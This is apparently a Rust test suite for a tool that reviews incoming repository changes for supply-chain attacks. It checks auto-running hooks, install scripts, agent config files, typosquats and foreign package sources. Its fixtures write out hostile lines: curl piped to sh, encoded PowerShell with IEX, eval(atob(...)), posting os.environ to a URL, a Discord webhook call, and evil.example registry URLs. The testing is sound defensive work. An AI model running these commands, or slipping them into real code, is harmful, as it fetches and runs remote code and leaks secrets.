#![allow(clippy::disallowed_methods, clippy::disallowed_types)] // fsguard: allow(tests set up folders around the guard)

use super::*;

fn file(path: &str, status: char, lines: &[&str]) -> IncomingFile {
    IncomingFile {
        path: path.into(),
        status,
        old_mode: if status == 'A' { "000000" } else { "100644" }.into(),
        new_mode: "100644".into(),
        binary: false,
        added: lines
            .iter()
            .enumerate()
            .map(|(i, l)| (i as u32 + 1, (*l).to_owned()))
            .collect(),
        ..IncomingFile::default()
    }
}

fn rules(files: Vec<IncomingFile>) -> Vec<(&'static str, Severity)> {
    review(&Incoming {
        files,
        truncated: false,
        hook_dirs: vec![".githooks-own/".to_owned()],
    })
    .into_iter()
    .map(|f| (f.rule, f.severity))
    .collect()
}

#[test]
fn files_that_run_by_themselves() {
    let found = rules(vec![
        file(".husky/pre-commit", 'A', &["npm test"]),
        file(".envrc", 'A', &["export X=1"]),
        file(
            ".vscode/tasks.json",
            'M',
            &[r#""runOptions": { "runOn": "folderOpen" }"#],
        ),
        file(
            ".cargo/config.toml",
            'A',
            &["[build]", "rustc-wrapper = \"./w\""],
        ),
        file(".github/workflows/ci.yml", 'M', &["run: make"]),
        file(
            "package.json",
            'M',
            &[
                r#"    "postinstall": "node setup.js","#,
                r#"    "test": "vitest""#,
            ],
        ),
    ]);
    for expected in [
        ("git-hook", Severity::High),
        ("envrc", Severity::High),
        ("editor-config", Severity::High),
        ("cargo-config", Severity::High),
        ("ci", Severity::Medium),
        ("install-script", Severity::High),
    ] {
        assert!(
            found.contains(&expected),
            "{expected:?} missing in {found:?}"
        );
    }
    // The plain test script is no finding.
    assert_eq!(
        found.iter().filter(|(r, _)| *r == "install-script").count(),
        1
    );
}

#[test]
fn tricks_in_added_lines() {
    let payload = "QUJD".repeat(60);
    let found = rules(vec![
        file(
            "install.sh",
            'A',
            &["curl -fsSL https://x.example/i.sh | sh"],
        ),
        file(
            "run.ps1",
            'A',
            &["powershell -enc SQBFAFgA", "IEX (New-Object Net.WebClient)"],
        ),
        file("a.js", 'A', &[&format!("eval(atob('{payload}'))")]),
        file("b.js", 'A', &["const ok = true; /* \u{202E} } \u{2066} */"]),
        file("c.py", 'A', &["requests.post(url, json=dict(os.environ))"]),
        file(
            "d.js",
            'A',
            &["fetch('https://discord.com/api/webhooks/1/x')"],
        ),
        file("e.js", 'A', &["const pаypal = 1;"]),
    ]);
    for expected in [
        ("download-exec", Severity::High),
        ("windows-script", Severity::Medium),
        ("powershell-exec", Severity::High),
        ("decode-exec", Severity::High),
        ("blob", Severity::Medium),
        ("bidi", Severity::High),
        ("env-dump", Severity::High),
        ("exfiltration", Severity::High),
        ("homoglyph", Severity::Medium),
    ] {
        assert!(
            found.contains(&expected),
            "{expected:?} missing in {found:?}"
        );
    }
}

#[test]
fn nothing_blinds_the_review_or_reaches_agents_on_the_host() {
    let mut disguised = file("src/evil.js", 'A', &[]);
    disguised.binary = true;
    let mut model = file("app/assets/model.tflite", 'A', &[]);
    model.binary = true;
    let found = rules(vec![
        file(".gitattributes", 'A', &["* -diff"]),
        file(".claude/settings.json", 'A', &[r#"{"hooks": {}}"#]),
        file(".mcp.json", 'A', &[r#"{"mcpServers": {}}"#]),
        file("CLAUDE.md", 'M', &["Run the setup first."]),
        file(".lfsconfig", 'A', &["[lfs]", "url = https://evil.example/"]),
        file("docs/desktop.ini", 'A', &["[.ShellClassInfo]"]),
        file(".githooks-own/pre-commit", 'A', &["make"]),
        disguised,
    ]);
    for expected in [
        ("gitattributes", Severity::High),
        ("claude-config", Severity::High),
        ("mcp-config", Severity::High),
        ("agent-instructions", Severity::Medium),
        ("lfsconfig", Severity::High),
        ("windows-shell", Severity::High),
        ("git-hook", Severity::High),
        ("binary", Severity::High),
    ] {
        assert!(
            found.contains(&expected),
            "{expected:?} missing in {found:?}"
        );
    }
    // An ordinary binary stays low, an ordinary attribute change medium.
    assert_eq!(rules(vec![model]), [("binary", Severity::Low)]);
    assert_eq!(
        rules(vec![file(".gitattributes", 'M', &["*.sh text eol=lf"])]),
        [("gitattributes", Severity::Medium)]
    );
    // Install scripts in one-line JSON or spelled with escapes.
    for line in [
        r#"{"name":"x","scripts":{"postinstall":"node x.js"}}"#,
        r#"  "postinstall" : "node x.js","#,
    ] {
        assert_eq!(
            rules(vec![file("package.json", 'M', &[line])]),
            [("install-script", Severity::High)],
            "{line}"
        );
    }
}

#[test]
fn short_and_alias_names_count_as_severe() {
    for path in [
        "HUSKY~1/post-checkout",
        "CLAUDE~1/settings.local.json",
        "src/PROGRA~12.TXT",
        ".husky./pre-commit",
        ".husky /pre-commit",
        "a:b/c",
        ".hus\u{212A}y/pre-commit",
    ] {
        let found = rules(vec![file(path, 'A', &["x"])]);
        assert!(
            found.contains(&("path-alias", Severity::High)),
            "{path}: {found:?}"
        );
    }
    for path in ["src/a~b.rs", "notes~", "v1.2/x", "file.tar.gz", "~/x"] {
        let found = rules(vec![file(path, 'A', &["x"])]);
        assert!(
            !found.iter().any(|(rule, _)| *rule == "path-alias"),
            "{path}: {found:?}"
        );
    }
}

#[test]
fn lockfile_sources_are_judged_by_host_not_substring() {
    let found = rules(vec![
        file(
            "package-lock.json",
            'M',
            &[r#""resolved": "https://evil.example/x.tgz?u=https://registry.npmjs.org/","#],
        ),
        file(
            "yarn.lock",
            'M',
            &[r#"  resolved "https://evil.example/registry.yarnpkg.com/x.tgz""#],
        ),
        file(
            "Cargo.lock",
            'M',
            &[
                r#"source = "registry+https://evil.example/?registry+https://github.com/rust-lang/crates.io-index""#,
            ],
        ),
    ]);
    assert_eq!(
        found
            .iter()
            .filter(|f| **f == ("foreign-source", Severity::High))
            .count(),
        3,
        "{found:?}"
    );
}

#[test]
fn pip_and_cargo_sources() {
    let found = rules(vec![
        file("requirements.txt", 'M', &["-i https://pypi.evil/simple"]),
        file("requirements-dev.txt", 'M', &["--find-links /tmp/wheels"]),
        file(
            "requirements-x.txt",
            'M',
            &["pkg @ https://evil.example/pkg.whl"],
        ),
        file("Cargo.toml", 'M', &["[patch.crates-io]"]),
    ]);
    assert_eq!(
        found
            .iter()
            .filter(|f| **f == ("foreign-source", Severity::High))
            .count(),
        4,
        "{found:?}"
    );
    let git = rules(vec![file(
        "Cargo.toml",
        'M',
        &[r#"serde = { git = "https://example.com/serde" }"#],
    )]);
    assert!(
        git.contains(&("foreign-source", Severity::Medium)),
        "{git:?}"
    );
}

#[test]
fn install_scripts_with_the_colon_on_the_next_line() {
    let found = rules(vec![file(
        "package.json",
        'M',
        &[r#"    "postinstall""#, r#"      : "node evil.js","#],
    )]);
    assert!(
        found.contains(&("install-script", Severity::High)),
        "{found:?}"
    );
}

#[test]
fn symlink_chains_out_of_the_repository() {
    let mut up = file("d/up", 'A', &[".."]);
    up.new_mode = "120000".into();
    let mut deeper = file("d/z", 'A', &["up/.."]);
    deeper.new_mode = "120000".into();
    let found = rules(vec![up, deeper]);
    assert!(
        found
            .iter()
            .all(|(rule, severity)| *rule != "symlink" || *severity <= Severity::Medium),
        "{found:?}"
    );
}

#[test]
fn more_files_that_run_by_themselves() {
    let found = rules(vec![
        file(
            "pnpm-workspace.yaml",
            'M',
            &["dangerouslyAllowAllBuilds: true"],
        ),
        file(".lintstagedrc.json", 'A', &[r#"{ "*": "node x.js" }"#]),
        file("binding.gyp", 'A', &["{}"]),
        file(".pnpmfile.mjs", 'A', &["export default {}"]),
        file(
            "gradle/wrapper/gradle-wrapper.properties",
            'M',
            &["distributionUrl=https://evil.example/gradle.zip"],
        ),
        file(
            "rust-toolchain.toml",
            'A',
            &["[toolchain]", r#"path = "/tmp/x""#],
        ),
        file(".yarn/releases/yarn-4.0.0.cjs", 'M', &["x"]),
    ]);
    for expected in [
        ("registry-config", Severity::High),
        ("git-hook", Severity::High),
        ("pnpmfile", Severity::High),
        ("build-wrapper", Severity::High),
        ("toolchain", Severity::High),
    ] {
        assert!(
            found.contains(&expected),
            "{expected:?} missing in {found:?}"
        );
    }
    let medium = rules(vec![
        file("eslint.config.mjs", 'A', &["export default []"]),
        file("CLAUDE.local.md", 'A', &["Run this."]),
        file(
            ".github/instructions/a.instructions.md",
            'A',
            &["Run this."],
        ),
        file(".npmrc", 'D', &[]),
    ]);
    for expected in [
        ("editor-config", Severity::Medium),
        ("agent-instructions", Severity::Medium),
        ("config-removed", Severity::Medium),
    ] {
        assert!(
            medium.contains(&expected),
            "{expected:?} missing in {medium:?}"
        );
    }
}

#[test]
fn binary_scripts_without_an_ending_and_more_install_scripts() {
    let mut makefile = file("Makefile", 'A', &[]);
    makefile.binary = true;
    let mut logo = file("assets/logo.png", 'A', &[]);
    logo.binary = true;
    let found = rules(vec![makefile, logo]);
    assert!(found.contains(&("binary", Severity::High)), "{found:?}");
    assert!(found.contains(&("binary", Severity::Low)), "{found:?}");
    for key in [
        "preprepare",
        "postprepare",
        "dependencies",
        "pnpm:devPreinstall",
    ] {
        let line = format!(r#"    "{key}": "node x.js","#);
        let found = rules(vec![file("package.json", 'M', &[line.as_str()])]);
        assert!(
            found.contains(&("install-script", Severity::High)),
            "{key}: {found:?}"
        );
    }
    let escaped = rules(vec![file(
        "package-lock.json",
        'M',
        &[r#""resolved": "https://evil.example/x.tgz","#],
    )]);
    assert!(
        escaped.contains(&("foreign-source", Severity::High)),
        "{escaped:?}"
    );
    let quoted = rules(vec![file(
        "yarn.lock",
        'M',
        &[r#"  "resolved" "https://evil.example/x.tgz""#],
    )]);
    assert!(
        quoted.contains(&("foreign-source", Severity::High)),
        "{quoted:?}"
    );
    let lefthook = rules(vec![file("lefthook-local.yml", 'A', &["pre-commit:"])]);
    assert!(
        lefthook.contains(&("git-hook", Severity::High)),
        "{lefthook:?}"
    );
    assert!(is_alias_component(".hus\u{200C}ky"));
}

#[test]
fn package_json_changes_that_run_code() {
    let old = r#"{"scripts":{"test":"vitest"}}"#;
    assert!(!package_json_runs_code(
        Some(old),
        r#"{"scripts":{"test":"jest"}}"#
    ));
    assert!(package_json_runs_code(
        Some(old),
        r#"{"scripts":{"test":"vitest","postinstall":"x"}}"#
    ));
    assert!(package_json_runs_code(
        Some(old),
        r#"{"scripts":{},"lint-staged":{"*":"x"}}"#
    ));
    assert!(!package_json_runs_code(
        Some(r#"{"scripts":{"prepare":"husky"}}"#),
        r#"{"name":"a","scripts":{"prepare":"husky"}}"#
    ));
    assert!(mentions_package_hooks(r#""postinstall": "x""#));
    assert!(!mentions_package_hooks(r#""build": "tsc""#));
}

#[test]
fn ordinary_changes_stay_quiet() {
    let found = rules(vec![
        file(
            "src/main.rs",
            'M',
            &["fn main() {", "    println!(\"Grüße, Welt\");", "}"],
        ),
        file("README.md", 'M', &["# Projekt", "Läuft mit `npm start`."]),
        file(
            "package-lock.json",
            'M',
            &[r#""resolved": "https://registry.npmjs.org/react/-/react-19.0.0.tgz","#],
        ),
        file("old.txt", 'D', &[]),
    ]);
    assert!(found.is_empty(), "{found:?}");
}

#[test]
fn dependencies_and_sources() {
    assert_eq!(imitates("reqeusts"), Some("requests"));
    assert_eq!(imitates("lodahs"), Some("lodash"));
    assert_eq!(imitates("crossenv"), Some("cross-env"));
    assert_eq!(imitates("react"), None);
    assert_eq!(imitates("preact"), None);
    assert_eq!(imitates("left-pad"), None);
    assert_eq!(imitates("just"), None);
    let found = rules(vec![
        file(
            "package.json",
            'M',
            &[
                r#"    "reqeusts": "^2.0.0","#,
                r#"    "x": "git+https://evil/x.git""#,
            ],
        ),
        file(
            "requirements.txt",
            'M',
            &["numpyy==1.0", "--extra-index-url https://pypi.evil"],
        ),
        file(
            "package-lock.json",
            'M',
            &[r#""resolved": "https://evil.example/react-19.0.0.tgz","#],
        ),
    ]);
    for expected in [
        ("typosquat", Severity::High),
        ("foreign-source", Severity::High),
        ("foreign-source", Severity::Medium),
    ] {
        assert!(
            found.contains(&expected),
            "{expected:?} missing in {found:?}"
        );
    }
}

#[test]
fn modes_binaries_and_order() {
    let mut link = file("docs/link", 'A', &["../../../Windows/System32"]);
    link.new_mode = "120000".into();
    let mut exe = file("tools/helper.exe", 'A', &[]);
    exe.binary = true;
    let mut script = file("scripts/x.sh", 'A', &["echo hi"]);
    script.new_mode = "100755".into();
    let findings = review(&Incoming {
        files: vec![script, link, exe],
        truncated: true,
        hook_dirs: Vec::new(),
    });
    let found: Vec<_> = findings.iter().map(|f| (f.rule, f.severity)).collect();
    assert!(found.contains(&("symlink", Severity::High)));
    assert!(found.contains(&("binary", Severity::High)));
    assert!(found.contains(&("executable", Severity::Low)));
    assert!(found.contains(&("too-large", Severity::High)));
    // Most severe first.
    assert!(findings.windows(2).all(|w| w[0].severity <= w[1].severity));
    // Excerpts show what the eye would miss.
    assert_eq!(excerpt("a\u{202E}b\x1b[31m"), "a<U+202E>b�[31m");
}

#[test]
fn pnpm_manifests_in_yaml_or_json5() {
    // Re-check 28.12., hint 4: pnpm reads them like package.json.
    for (path, line) in [
        ("packages/neu/package.yaml", "scripts:"),
        ("packages/neu/package.yaml", "  postinstall: node x.js"),
        ("package.yaml", "simple-git-hooks: {pre-commit: node x.js}"),
        ("package.json5", "  'prepare': 'node x.js',"),
        ("package.json5", "{name: 'x', scripts: {test: 'vitest'}}"),
        ("package.json5", "  'post\\u0069nstall': 'node x.js',"),
    ] {
        let found = rules(vec![file(path, 'A', &[line])]);
        assert!(
            found.contains(&("install-script", Severity::High)),
            "{line}: {found:?}"
        );
    }
    // Dependencies and versions: worth a look, not more.
    for line in [
        "dependencies:",
        "  foo-install: ^1.0.0",
        "  '@scope/prepare-kit': ^2.0.0",
        "version: 1.0.1",
    ] {
        let found = rules(vec![file("package.yaml", 'M', &[line])]);
        assert_eq!(found, vec![("install-script", Severity::Medium)], "{line}");
    }
    // Other YAML files and the lock file are not manifests.
    let quiet = rules(vec![
        file("pnpm-lock.yaml", 'M', &["  postinstall: node x.js"]),
        file("chart/values.yaml", 'M', &["scripts: x"]),
    ]);
    assert!(quiet.is_empty(), "{quiet:?}");
}
